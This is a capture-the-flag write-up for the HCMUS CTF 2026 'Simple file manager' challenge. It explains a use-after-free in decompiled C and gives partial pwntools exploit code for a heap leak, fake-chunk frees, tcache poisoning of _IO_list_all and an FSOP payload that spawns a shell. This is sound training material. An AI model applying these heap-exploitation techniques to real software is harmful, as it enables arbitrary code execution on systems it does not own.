# Simple file manager - HCMUS CTF QUALs 2026
The challenge is a custom terminal interface that allows user to use basic linux command such as ls, cd, mkdir. 

The main bug is a `UAF` in `read_file` function after it have attempted to show us the content of chosen file
```c
int read_file()
{
...
v0 = (dir *)here();

if ( v0 != nullptr )
{
printf(format: "file idx: ");
idx = get_long();
if ( idx > 0xF )
{
    LODWORD(v10) = puts(s: "bad idx");
}
else
{
    file_ptr = v0->files[idx];
    if ( file_ptr != nullptr )
    {
    printf(format: "mode    : %o\n", file_ptr->mode);
    printf(format: "chksum  : %08x\n", file_ptr->checksum);
    printf(format: "size    : %zu\n", file_ptr->size);
    printf(format: "data    : ");
    size = file_ptr->size;
    min_size = 4096;
    if ( size <= 0x1000 )
        min_size = file_ptr->size;
    final_size = size - min_size;
    writen(a1: (__int64)file_ptr->data, a2: min_size);
    next_ptr = file_ptr->next;
    free(ptr: file_ptr); // It doesnt clear the file pointer
...
```
Furthermore, We can choose arbitrary size to write, which allocates new object with `<size> + 0x18`:
```c
int write_file()
{
...
  dir_ptr = (dir *)here();
  if ( dir_ptr != nullptr )
  {
    printf(format: "file idx: ");
    idx = get_long();
    if ( idx > 0xF )
    {
      LODWORD(v14) = puts(s: "bad idx");
      return v14;
    }
    min_size = 4096;
    printf(format: "size: ");
    size = get_long();
    if ( size <= 0x1000 )
      min_size = size;
    final_size = size - min_size;
    file_ptr = (file *)malloc(size: min_size + 0x18);
    v8 = file_ptr;
    if ( file_ptr == nullptr )
      goto LABEL_18;
    dir_ptr->files[idx] = file_ptr;
    data = file_ptr->data;
    file_ptr->mode = 420;
    file_ptr->size = size;
    file_ptr->next = nullptr;
    readn(a1: (__int64)file_ptr->data, a2: min_size);
...
```
From what we got, we can have arbitrary malloc with max size at `0x1000` and a `UAF` in `read_file`. Not only that, users can control the size of `a custom file struct` to be `the same size` as `dir struct`.

```c
struct dir {
    char name[0x10];
    struct file *files[16];
}; // 0x90 bytes

struct file {
    uint32_t mode;       // +0x00
    uint32_t checksum;   // +0x04
    uint64_t size;       // +0x08
    struct ext *next;    // +0x10
    char data[];         // 0x18 in min size
};
```
From there, we can reclaim the `UAF` chunk by allocate new `directory` by option `3. mkdir`. This option let us write first 16 bytes as `name` variable, which overwrites `size` variable of `custom file struct`. As a result, user can fake `size` variable to a arbitrary value, allowing us to leak the whole heap data.

```py
# Free victim 
read_file(0)

# Reclaim victim and fake size
mkdir(1, b"j"*0xf)

# leak whole heap data
read_file(0)
```
Furthermore, after the leak, the `UAF` chunk is supposed to be freed again, which is stored as a `dir struct pointer`. That means we can reclaim it then fake `file pointer` at ` struct file *files[16];` field.

By expose the `free` mechanic of `read_file`, we can free our fake chunk, which gives us the ability to overlap chunk and set up `tcache poison`

The victim chunk is supposed to be at `0x55555555d340`, we attempt to write from `0x55555555d358` in `write_file` function. You can see that I faked 2 chunk at `0x55555555d360` and `0x55555555d380`
![alt text](image.png)

We can free a fake chunk if it satisfy a constraint. For example, `0x55555555d360` when being freed, it will take address of that chunk's metadata then calculate `0x55555555d350+0ax0 = 0x55555555d3f0`. From there, it checks the size of the next chunk at `0x55555555d3f0` to know if it is `inuse` or `freed`, so I need to enable bit 1 to satisfy `inused` chunk. Then the allocator misunderstood it as a real chunk and I successfully freed it as a valid chunk

The constraint to free a fake chunk:

- `fake chunk + <fake chunk size> = metadata of next chunk`: `prev_inuse bit of next chunk must be on ( = 1)
- `prev_inuse bit` of fake chunk should be on ( = 1 ) to avoid consolidation if fake chunk size is >= 0x420


- Script:
```py
load = flat(
    0xA1, heap_base+0x360, 
    0, 0,
    0xA1, heap_base+0x380,
    0, 0,
).ljust(0x78, b'\x00')

# Reclaim dir pointer and fake file pointer inside it
# Causing a type confusing
write_file(12, load)
cd(1)

# Create pad chunk for later tcache poison
write_file(9, b"L" * 0x78)

read_file(9)

read_file(6)

read_file(2)

fake_sl = ((heap_base+0x380) >> 12 ) ^ libc.sym._IO_list_all-0x20

load = flat(
    0xa1,
    fake_sl, 0, 
    0, 0,
    0, 0,
    0, 0,
    0, 0,
    0xa0, 0x41
).ljust(0x78, b'h')
# Fake safe linking
write_file(10, load)


write_file(10, b'h'*0x78)

load = flat(
    0, heap_base+0x8a0,
# Successfully triggered tcache poison    
).ljust(0x78, b'\0')

```
> ***As a result, I successfully overwrote `IO_list_all`, trigger fsop later that***

My fsop chunk:
```c
0x55555555d8a0	0x3b01010101010101	0x0000000000006873	.......;sh......
0x55555555d8b0	0x0000000000000000	0x0000000000000000	................
0x55555555d8c0	0x0000000000000000	0x0000155555250d60	........`.%UU...
0x55555555d8d0	0x0000000000000000	0x0000000000000000	................
0x55555555d8e0	0x0000000000000000	0x0000000000000000	................
0x55555555d8f0	0x0000000000000000	0x0000000000000000	................
0x55555555d900	0x0000000000000000	0x000015555541a780	..........AUU...
0x55555555d910	0x0000000000000000	0xffffffffffffffff	................
0x55555555d920	0x0000000000000000	0x000055555555d000	..........UUUU..
0x55555555d930	0xffffffffffffffff	0x0000000000000000	................
0x55555555d940	0x000055555555d990	0x0000000000000000	..UUUU..........
0x55555555d950	0x0000000000000000	0x0000000000000000	................
0x55555555d960	0x0000000000000000	0x0000000000000000	................
0x55555555d970	0x0000000000000000	0x00001555554160c0	.........`AUU...
0x55555555d980	0x0000000000000000	0x0000000000000000	................
0x55555555d990	0x0000000000000000	0x0000000000000000	................
0x55555555d9a0	0x0000000000000000	0x0000000000000000	................
0x55555555d9b0	0x0000000000000000	0x0000000000000000	................
0x55555555d9c0	0x0000000000000000	0x0000000000000000	................
0x55555555d9d0	0x0000000000000000	0x0000000000000000	................
0x55555555d9e0	0x0000000000000000	0x0000000000000000	................
0x55555555d9f0	0x0000000000000000	0x0000000000000000	................
0x55555555da00	0x0000000000000000	0x0000000000000000	................
0x55555555da10	0x0000000000000000	0x0000000000000000	................
0x55555555da20	0x0000000000000000	0x0000000000000000	................
0x55555555da30	0x0000000000000000	0x0000000000000000	................
0x55555555da40	0x0000000000000000	0x0000000000000000	................
0x55555555da50	0x0000000000000000	0x0000000000000000	................
0x55555555da60	0x0000000000000000	0x0000000000000000	................
0x55555555da70	0x000055555555d860	0x0000000000000000	`.UUUU..........
```